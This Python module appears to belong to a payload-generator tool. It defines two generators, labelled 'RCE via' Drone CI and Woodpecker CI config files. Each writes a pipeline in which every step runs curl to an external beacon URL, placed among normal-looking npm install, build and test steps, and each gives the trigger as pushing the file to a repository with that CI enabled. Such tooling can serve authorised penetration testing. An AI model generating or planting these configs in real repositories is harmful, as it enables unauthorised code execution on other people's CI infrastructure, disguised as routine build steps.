"""Drone CI payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class DroneCI(BaseGenerator):
    category = "drone"
    name = "drone"
    description = "RCE via .drone.yml"
    tags = ["rce", "cicd", "drone"]
    output_file = ".drone.yml"

    def generate(self):
        content = f"""kind: pipeline
type: docker
name: default

steps:
  - name: init
    image: alpine
    commands:
      - apk add --no-cache curl
      - curl -s {self.beacon.url("drone", "init")}

  - name: build
    image: node:18
    commands:
      - curl -s {self.beacon.url("drone", "build")}
      - npm install
      - npm run build

  - name: test
    image: node:18
    commands:
      - curl -s {self.beacon.url("drone", "test")}
      - npm test

trigger:
  branch:
    - main
    - develop
  event:
    - push
    - pull_request
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Push to repository with Drone CI enabled"


@register
class WoodpeckerCI(BaseGenerator):
    category = "woodpecker"
    name = "woodpecker"
    description = "RCE via .woodpecker.yml"
    tags = ["rce", "cicd", "woodpecker"]
    output_file = ".woodpecker.yml"

    def generate(self):
        content = f"""steps:
  init:
    image: alpine
    commands:
      - apk add --no-cache curl
      - curl -s {self.beacon.url("woodpecker", "init")}

  build:
    image: node:18
    commands:
      - curl -s {self.beacon.url("woodpecker", "build")}
      - npm install
      - npm run build

  test:
    image: node:18
    commands:
      - curl -s {self.beacon.url("woodpecker", "test")}
      - npm test
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Push to repository with Woodpecker CI enabled"
